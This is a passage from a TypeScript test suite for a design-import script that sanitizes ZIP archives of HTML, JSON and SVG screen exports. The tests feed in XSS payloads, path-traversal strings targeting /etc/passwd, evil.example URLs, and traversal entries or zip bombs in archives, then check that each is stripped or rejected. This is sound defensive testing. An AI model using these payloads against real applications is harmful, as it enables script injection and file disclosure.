    const skill = readFileSync(resolve(process.cwd(), '.agents/skills/design-tools/SKILL.md'), 'utf8');
    expect(skill).toContain('~/Downloads/octo-1230-v215-all.zip');
  });

  it('cleans mixed-slash URLs end-to-end during import and rejects them in verification', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ src: '///evil.example/x.png' }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('external URL in arkUIDSL.json: //evil.example/x.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="///evil.example/x.png"></body></html>',
        },
        {
          name: 'Screen1/octo-mcp-html-export/arkUIDSL.json',
          data: JSON.stringify({ src: '&#92;&#92;evil.example/x.png' }),
        },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
      ]);
      const out = join(work, 'out');
      const log = execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const json = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(html).not.toContain('evil.example');
      expect(json).not.toContain('evil.example');
      expect(log).toContain('remaining external URLs=0');
      const verified = verifyBatchStatic(out);
      expect(verified.globalErrors).toEqual([]);
      expect(verified.results.get('Screen1')!.errors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects trace failure on a non-exception numeric PNG during import', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/7_9.png"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/7_9.png', data: 'not a png' },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/cannot vectorize PNG asset Screen1\/7_9\.png: trace failed:/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects a non-numeric PNG whose synthesis and trace both fail during import', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/logo.png"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/logo.png', data: png(20, 20) },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/cannot vectorize PNG asset Screen1\/logo\.png: trace failed:/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects PNG bytes stored under non-PNG extensions', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    for (const ext of ['jpg', 'gif', 'webp']) {
      const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
      const temp = makeTempDir('design-import-temp-', TEMP_BASE);
      try {
        const zipPath = join(work, 'fixture.zip');
        writeZip(zipPath, [
          {
            name: 'Screen1/octo-mcp-html-export/index.html',
            data: `<!DOCTYPE html><html><body><img src="assets/photo.${ext}"></body></html>`,
          },
          { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
          { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
          { name: `Screen1/assets/photo.${ext}`, data: png(20, 20) },
        ]);
        const out = join(work, 'out');
        let errorOutput = '';
        try {
          execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
        } catch (err) {
          const e = err as { stderr?: Buffer; stdout?: Buffer };
          errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
        }
        expect(errorOutput).toMatch(/cannot vectorize raster asset Screen1\/photo\.(?:jpg|gif|webp): trace failed:/);
        expect(existsSync(out)).toBe(false);
      } finally {
        rmSync(work, { recursive: true, force: true });
        rmSync(temp, { recursive: true, force: true });
      }
    }
  });

  it('strips active HTML content, remote script/link tags, and non-local URLs', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><head>
<script src="https://cdn.example/tailwindcss/index.js"></script>
<script src="https://cdn.example/app.js"></script>
<script>alert(1)</script>
<link rel="stylesheet" href="https://cdn.example/app.css">
</head><body>
<a href="javascript:alert(1)">js</a>
<a href="file:///etc/hostname">file</a>
<img src="assets/a.png" onerror="alert(1)">
</body></html>`, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(out).toContain('<script src="../_shared/tailwind-play.js"></script>');
    expect(out).not.toContain('cdn.example');
    expect(out).not.toContain('alert(1)');
    expect(out).not.toContain('onerror');
    expect(out).not.toContain('javascript:');
    expect(out).not.toContain('file:');
    expect(out).not.toContain('<link');
    expect(out).not.toContain('src=""');
    expect(out).not.toContain('href=""');
  });

  it('sanitizes active and remote CSS URLs inside class arbitrary properties', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<div class="[background-image:url(javascript:alert(1))] [background-image:url(&#39;https://cdn.example/x.png&#39;)] bg-[url(javascript:alert(2))] p-4"></div>
</body></html>`, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(out).not.toContain('javascript:');
    expect(out).not.toContain('cdn.example');
    expect(out).toContain('background-image:none');
    expect(out).toContain('bg-[none]');
    expect(out).toContain('p-4');
  });

  it('rewrites or drops protocol-relative and entity-encoded HTML URLs and rejects raster data URIs', () => {
    const dataUri = 'data:image/png;base64,iVBORw0KGgo=';
    const svgUri = 'data:image/svg+xml,%3Csvg%3Ehttp://example%3C/svg%3E';
    const input = `<!DOCTYPE html><html><body>
<img src="//cdn.example/pix/remote.png">
<img src="&#104;ttps://cdn.example/pix/entity.png">
<img src="${svgUri}">
<a href="${svgUri}">bad</a>
<style>.x{background-image:url(${dataUri})}</style>
</body></html>`;
    const out = applyHtmlFixes(input, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
      resolveRemote: (name: string) => (name === 'remote.png' ? '../_shared/assets/111111111111.svg' : null),
    });
    expect(out).toContain('../_shared/assets/111111111111.svg');
    expect(out).not.toContain('cdn.example');
    expect(out).not.toContain('data:image');
    expect(out).not.toContain('data:image/svg+xml');
    expect(out).toContain('background-image:none');
    expect(findExternalUrls(out)).toEqual([]);
  });

  it('rejects relative traversal and encoded/backslash variants in HTML, CSS, SVG, and verifier checks', () => {
    expect(isDisallowedUrlValue('../../outside.html')).toBe(true);
    expect(isDisallowedUrlValue('../outside.png')).toBe(true);
    expect(isDisallowedUrlValue('%2e%2e/%2e%2e/outside.png')).toBe(true);
    expect(isDisallowedUrlValue('..\\..\\outside.png')).toBe(true);
    expect(isDisallowedUrlValue('%2f/evil.png')).toBe(true);
    expect(isDisallowedUrlValue('&#x2f;/evil.png')).toBe(true);
    expect(isDisallowedUrlValue('%3f/../../../etc/passwd')).toBe(true);
    expect(isDisallowedUrlValue('%23/../../../etc/passwd')).toBe(true);
    expect(isDisallowedUrlValue('../_shared/assets/a.svg')).toBe(false);
    expect(isDisallowedUrlValue('assets/a.svg')).toBe(false);
    expect(isDisallowedUrlValue('../_shared/assets/a.png')).toBe(true);
    expect(isDisallowedUrlValue('assets/a.png')).toBe(true);
    expect(isDisallowedUrlValue('data:image/png;base64,AAAA')).toBe(true);
    expect(isDisallowedUrlValue('data:image/svg+xml,AAAA')).toBe(true);

    const htmlOut = applyHtmlFixes(`<!DOCTYPE html><html><body>
<a href="../../outside.html">x</a>
<img src="../../outside.png">
<div style="background:url(../../outside.png)"></div>
<style>.x{background:url(../../outside.png)}</style>
</body></html>`, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(htmlOut).not.toContain('outside.html');
    expect(htmlOut).not.toContain('outside.png');
    expect(htmlOut).toContain('background:none');

    const encodedOut = applyHtmlFixes(`<!DOCTYPE html><html><body>
<a href="%2f/evil.png">a</a>
<img src="&#x2f;/evil.png">
<a href="%3f/../../../etc/passwd">b</a>
<a href="%23/../../../etc/passwd">c</a>
</body></html>`, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
    expect(encodedOut).not.toContain('evil.png');
    expect(encodedOut).not.toContain('/etc/passwd');
    expect(encodedOut).not.toContain('passwd');

    const svgOut = neutralizeSvgExternalUrls(
      '<svg xmlns="http://www.w3.org/2000/svg"><image href="../../outside.png"/><rect style="fill:url(../../outside.png)"/></svg>',
    );
    expect(svgOut).not.toContain('outside.png');
    expect(svgOut).toContain('<svg');
    expect(neutralizeSvgExternalUrls(svgOut)).toBe(svgOut);
  });

  it('enforces an SVG element/attribute allow-list and catches Unicode-prefixed scripts and quote-smear namespaces', () => {
    const out = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg">
<foreignObject><iframe srcdoc="<script>alert(1)</script>"></iframe></foreignObject>
<script>alert(2)</script>
<é:script>alert(3)</é:script>
<rect onload="alert(4)" srcdoc="x" width="1" height="1"/>
<image href="../../outside.png"/>
</svg>`);
    expect(out).not.toMatch(/foreignObject|iframe|srcdoc|script|onload|outside\.png/i);
    expect(out).toContain('<svg');
    expect(out).toMatch(/<rect\s+width="1" height="1"\/>/);

    expect(findExternalUrls('<svg data="&#120;mlns=&#39;" data2="https://evil.example/x &#39;"></svg>'))
      .toEqual(['https://evil.example/x']);
    const smeared = neutralizeSvgExternalUrls(
      '<svg data="&#120;mlns=&#39;" data2="https://evil.example/x &#39;"></svg>',
    );
    expect(findExternalUrls(smeared)).toEqual([]);
    expect(hasSvgScriptElement('<svg><é:script>alert(1)</é:script></svg>')).toBe(true);
    expect(findActiveHtmlContent('<svg><é:script>alert(1)</é:script></svg>').join('\n'))
      .toMatch(/inline script content|disallowed active element/);
  });

  it('rewrites string-form @import rules through rewriteAssetRefs', () => {
    const rewritten = rewriteAssetRefs(
      '<style>@import "assets/a.png"; @import \'assets/b.png\'; @import &quot;assets/a.png&quot;; @import &apos;assets/a.png&apos;; @import &#000039;assets/a.png&#000039;; background:url(&apos;assets/a.png&apos;)</style>',
      'a.png',
      '../_shared/assets/111111111111.png',
    );
    expect(rewritten).toContain('@import "../_shared/assets/111111111111.png"');
    expect(rewritten).toContain('@import \'assets/b.png\'');
    expect(rewritten).toContain('@import &quot;../_shared/assets/111111111111.png&quot;');
    expect(rewritten).toContain('@import &apos;../_shared/assets/111111111111.png&apos;');
    expect(rewritten).toContain('@import &#000039;../_shared/assets/111111111111.png&#000039;');
    expect(rewritten).toContain('url(&apos;../_shared/assets/111111111111.png&apos;)');
    expect(rewritten).not.toContain('assets/a.png');
  });

  it('rewrites and sanitizes comment-separated @import rules in HTML', () => {
    const target = '../_shared/assets/111111111111.png';
    const rewritten = rewriteAssetRefs(
      '<style>@import/**/"assets/a.png"; @import/* x */ \'assets/a.png\';</style>',
      'a.png',
      target,
    );
    expect(rewritten).toContain(`@import/**/"${target}"`);
    expect(rewritten).toContain(`@import/* x */ '${target}'`);
    expect(rewritten).not.toContain('assets/a.png');
    const out = applyHtmlFixes(`<!DOCTYPE html><html><head><style>@import/**/"https://cdn.example/x.css";@import/* y */ url('https://cdn.example/y.css');</style></head><body></body></html>`, {
      fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map(),
    });
    expect(out).not.toMatch(/@import/);
    expect(out).not.toContain('cdn.example');
    expect(extractHtmlRefs(out).filter((ref) => ref.kind.includes('style'))).toEqual([]);
    expect(findActiveHtmlContent(out)).toEqual([]);
  });

  it('drops whole unresolved remote srcset candidates without orphan descriptors', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<img src="assets/a.svg" srcset="https://cdn.example/x 1x, assets/b.svg 2x">
<source srcset="https://cdn.example/y 1x">
<source srcset="https://cdn.example/z 1x, assets/b.svg 2x">
</body></html>`, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(out).toContain('srcset="assets/b.svg 2x"');
    expect(out).toContain('<source srcset="assets/b.svg 2x">');
    expect(out).not.toMatch(/\b1x\b/);
    expect(out).not.toContain('cdn.example');
  });

  it('drops mixed resolvable/unresolvable JSON properties without leaving unreferenced assets', async () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const okSvg = svg(99, 99);
      const inlinePng = await sharp({ create: { width: 2, height: 2, channels: 4, background: { r: 200, g: 10, b: 10, alpha: 1 } } }).png().toBuffer();
      const zipPath = join(work, 'fixture.zip');
      const html = `<!DOCTYPE html><html><head></head><body>
<img src="//cdn.example/pix/remote.svg"><img src="&#104;ttps://cdn.example/pix/entity.svg">
<img src="data:image/svg+xml,%3Csvg%3Ehttp://example%3C/svg%3E">
<style>.x{background:url(data:image/png;base64,${inlinePng.toString('base64')})}</style>
</body></html>`;
      const json = JSON.stringify({
        ui: {
          children: [
            { styles: { backgroundImage: 'url("https://cdn.example/pix/ok.svg") url("https://cdn.example/pix/missing.png")' } },
            { styles: { backgroundImage: 'url(//cdn.example/pix/remote.svg)' } },
          ],
        },
      });
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: html },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: json },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/ok.svg', data: okSvg },
        { name: 'Screen1/assets/remote.svg', data: svg(20, 20) },
        { name: 'Screen1/assets/entity.svg', data: svg(30, 30) },
        { name: '.hidden/junk.txt', data: 'ignored' },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      const temp = makeTempDir('design-import-temp-', TEMP_BASE);
      const log = execFileSync(process.execPath, [resolve(process.cwd(), 'scripts/design-import-1230.mjs'),
        zipPath, out, temp], { encoding: 'utf8' });
      expect(log).toContain('Remote URL dropped: Screen1:ui.children[0].styles.backgroundImage https://cdn.example/pix/missing.png');
      expect(log).not.toContain('ok.png');
      const files = readdirSync(join(out, '_shared/assets')).sort();
      expect(files).toHaveLength(3);
      expect(files.some((name) => name.endsWith('.png'))).toBe(false);
      expect(existsSync(join(out, '_shared/assets', sharedAssetName(okSvg, 'svg')))).toBe(false);
      expect(existsSync(join(out, '.hidden'))).toBe(false);
      const outHtml = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const outJson = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(outHtml).not.toContain('data:image');
      expect(outHtml).not.toContain('data:image/svg+xml');
      expect(findExternalUrls(outHtml)).toEqual([]);
      expect(findExternalUrls(outJson)).toEqual([]);
      expect(outJson).not.toContain('ok.svg');
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rewrites srcset and JSON CSS asset refs and emits verifier-clean HTML', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const svgA = svg(32, 32);
      const svgB = svg(64, 64);
      const svgC = svg(96, 96);
      const html = `<!DOCTYPE html><html><head>
<script src="https://cdn.example/tailwindcss/index.js"></script>
<script src="https://cdn.example/app.js"></script>
<script>alert(1)</script>
<link rel="stylesheet" href="https://cdn.example/app.css">
</head><body>
<a href="javascript:alert(1)">js</a>
<a href="file:///etc/hostname">file</a>
<img src="assets/a.svg" srcset="assets/b.svg 2x" onerror="alert(1)">
<img src="file:///etc/hostname">
</body></html>`;
      const json = JSON.stringify({
        ui: {
          children: [
            { styles: { backgroundImage: 'url("assets/a.svg")' } },
            { styles: { backgroundImage: '@import "assets/c.svg"' } },
            { styles: { backgroundImage: 'image-set("assets/c.svg" 1x)' } },
          ],
        },
      });
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: html },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: json },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: svgA },
        { name: 'Screen1/assets/b.svg', data: svgB },
        { name: 'Screen1/assets/c.svg', data: svgC },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outHtml = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const outJson = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(outHtml).toContain('../_shared/assets/');
      expect(outHtml).toMatch(/srcset="\.\.\/_shared\/assets\/[0-9a-f]{12}\.svg 2x"/);
      expect(outHtml).not.toContain('assets/b.svg');
      expect(outHtml).not.toContain('cdn.example');
      expect(outHtml).not.toContain('<link');
      expect(outHtml).not.toContain('alert(1)');
      expect(outHtml).not.toContain('onerror');
      expect(outHtml).not.toContain('javascript:');
      expect(outHtml).not.toContain('file:');
      expect(outHtml).not.toContain('src=""');
      expect(outHtml).not.toContain('href=""');
      expect(outJson).toContain('../_shared/assets/');
      expect(outJson).toContain('image-set(\\"../_shared/assets/');
      expect(outJson).not.toContain('assets/a.svg');
      expect(outJson).not.toContain('assets/c.svg');
      const verify = verifyBatchStatic(out);
      const screen = verify.results.get('Screen1')!;
      expect(screen.errors).toEqual([]);
      expect(screen.missing).toBe(0);
      expect(screen.external).toBe(0);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('refuses to resolve remote basenames to active HTML archive assets', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const evil = '<!DOCTYPE html><html><body><script>alert(1)</script></body></html>';
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="https://cdn.example/evil.html"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/evil.html', data: evil },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      expect(readdirSync(join(out, '_shared/assets'))).toEqual([]);
      const outHtml = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(outHtml).not.toContain('evil.html');
      expect(outHtml).not.toContain('<img');
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rewrites entity-quoted JSON CSS refs and emits verifier-clean output', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const json = JSON.stringify({
        ui: {
          children: [
            { styles: { backgroundImage: 'url(&quot;assets/a.svg&quot;)' } },
            { styles: { backgroundImage: '@import &quot;assets/a.svg&quot;' } },
            { styles: { backgroundImage: '@import &apos;assets/a.svg&apos;' } },
            { styles: { backgroundImage: '@import &#000039;assets/a.svg&#000039;' } },
            { styles: { backgroundImage: '@im&#112;ort "assets/a.svg"' } },
            { styles: { backgroundImage: '@import/**/"assets/a.svg"' } },
          ],
        },
      });
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><div>x</div></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: json },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: svg(16, 16) },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outJson = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(outJson).not.toContain('assets/a.svg');
      expect(outJson).not.toContain('/**/');
      expect(outJson).toContain('../_shared/assets/');
      const parsedJson = JSON.parse(outJson);
      expect(parsedJson.ui.children[4].styles.backgroundImage)
        .toMatch(/^@import "\.\.\/_shared\/assets\/[0-9a-f]{12}\.svg"$/);
      expect(parsedJson.ui.children[5].styles.backgroundImage)
        .toMatch(/^@import "\.\.\/_shared\/assets\/[0-9a-f]{12}\.svg"$/);
      const verify = verifyBatchStatic(out);
      const screen = verify.results.get('Screen1')!;
      expect(screen.errors).toEqual([]);
      expect(screen.missing).toBe(0);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects traversal entries and quota bombs from archive extraction', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
      const traversalZip = join(work, 'traversal.zip');
      writeZip(traversalZip, [{ name: '../escape.txt', data: 'x' }]);
      const out = join(work, 'out');
      const temp = makeTempDir('design-import-temp-', TEMP_BASE);
      let traversalError = '';
      try {
        execFileSync(process.execPath, [script, traversalZip, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        traversalError = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(traversalError).toContain('unsafe archive entry');
      expect(existsSync(join(work, 'escape.txt'))).toBe(false);
      expect(existsSync(out)).toBe(false);

      const bombZip = join(work, 'bomb.zip');
      const py = `import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("Screen1/bomb.bin", b"0" * (1024 * 1024))
`;
      execFileSync('python3', ['-c', py, bombZip]);
      let bombError = '';
      try {
        execFileSync(process.execPath, [script, bombZip, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        bombError = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(bombError).toMatch(/compression ratio|size limit|exceeds/i);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('counts directory entries toward the archive entry limit', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'dirs.zip');
      const py = `import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as z:
    for i in range(10001):
        z.writestr(f"d{i}/", b"")
`;
      execFileSync('python3', ['-c', py, zipPath]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [
          resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
        ], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/more than 10000 entries|entry count limit/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('caps archive size and entry count before JSON serialization', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const oversized = join(work, 'oversized.zip');
      writeFileSync(oversized, '');
      truncateSync(oversized, ZIP_LIMITS.maxArchiveBytes + 1);
      expect(() => listArchiveEntries(oversized)).toThrow(/size limit/);

      const many = join(work, 'many.zip');
      const py = `import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as z:
    for i in range(10001):
        z.writestr(f"d{i}/", b"")
`;
      execFileSync('python3', ['-c', py, many]);
      expect(() => listArchiveEntries(many)).toThrow(/more than 10000 entries/);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects oversized central directory declarations before opening ZipFile', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const zipPath = join(work, 'huge-dir.zip');
      writeZip(zipPath, []);
      const bytes = readFileSync(zipPath);
      bytes.writeUInt32LE(ZIP_LIMITS.maxCentralDirectoryBytes + 1, bytes.length - 22 + 12);
      writeFileSync(zipPath, bytes);
      expect(() => listArchiveEntries(zipPath)).toThrow(/central directory exceeds size limit/);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects high-count ZIP64 archives before parsing with bounded memory and time', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const probe = join(work, 'probe.mjs');
      const scriptUrl = pathToFileURL(resolve(process.cwd(), 'scripts/design-import-1230.mjs')).href;
      writeFileSync(probe, `import { listArchiveEntries } from ${JSON.stringify(scriptUrl)};
try {
  listArchiveEntries(process.argv[2]);
  process.exit(2);
} catch (error) {
  process.stdout.write(error?.message ?? String(error));
}
`);
      const py = `import resource, subprocess, sys, time
start = time.monotonic()
p = subprocess.run(sys.argv[1:], capture_output=True, text=True)
ms = int((time.monotonic() - start) * 1000)
rss = resource.getrusage(resource.RUSAGE_CHILDREN).ru_maxrss
print(f"{p.returncode}|{ms}|{rss}|{(p.stdout + p.stderr).strip()}")
`;
      for (const [eocdCount, declaredCount] of [[0xffff, 200_000], [1, 200_000], [1, 1]]) {
        const many = join(work, `many-zip64-${eocdCount}-${declaredCount}.zip`);
        writeManyDirsZip64(many, 200_000, eocdCount, declaredCount);
        expect(statSync(many).size).toBeLessThan(ZIP_LIMITS.maxArchiveBytes);
        const raw = execFileSync('python3', ['-c', py, process.execPath, probe, many], { encoding: 'utf8' });
        const [code, ms, rss, message] = raw.trim().split('|');
        expect(code).toBe('0');
        expect(message).toMatch(/more than 10000 entries/);
        expect(Number(ms)).toBeLessThan(2000);
        expect(Number(rss)).toBeLessThan(80 * 1024);
      }
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  }, 20_000);

  it('rejects archives exceeding the total filename byte budget', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const manyNames = join(work, 'many-names.zip');
      const py = `import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as z:
    for i in range(70):
        z.writestr("a" * 65000 + str(i), b"")
`;
      execFileSync('python3', ['-c', py, manyNames]);
      expect(() => listArchiveEntries(manyNames)).toThrow(/filename byte limit/);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects a zip with zero screen directories without replacing existing output', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'empty.zip');
      writeZip(zipPath, [
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      mkdirSync(out, { recursive: true });
      writeFileSync(join(out, 'keep.txt'), 'old output');
      const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toContain('no screen directories');
      expect(readFileSync(join(out, 'keep.txt'), 'utf8')).toBe('old output');
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('derives the default temp root from TMPDIR', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const customTmp = mkdtempSync(join(tmpdir(), 'design-tmpdir-override-'));
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
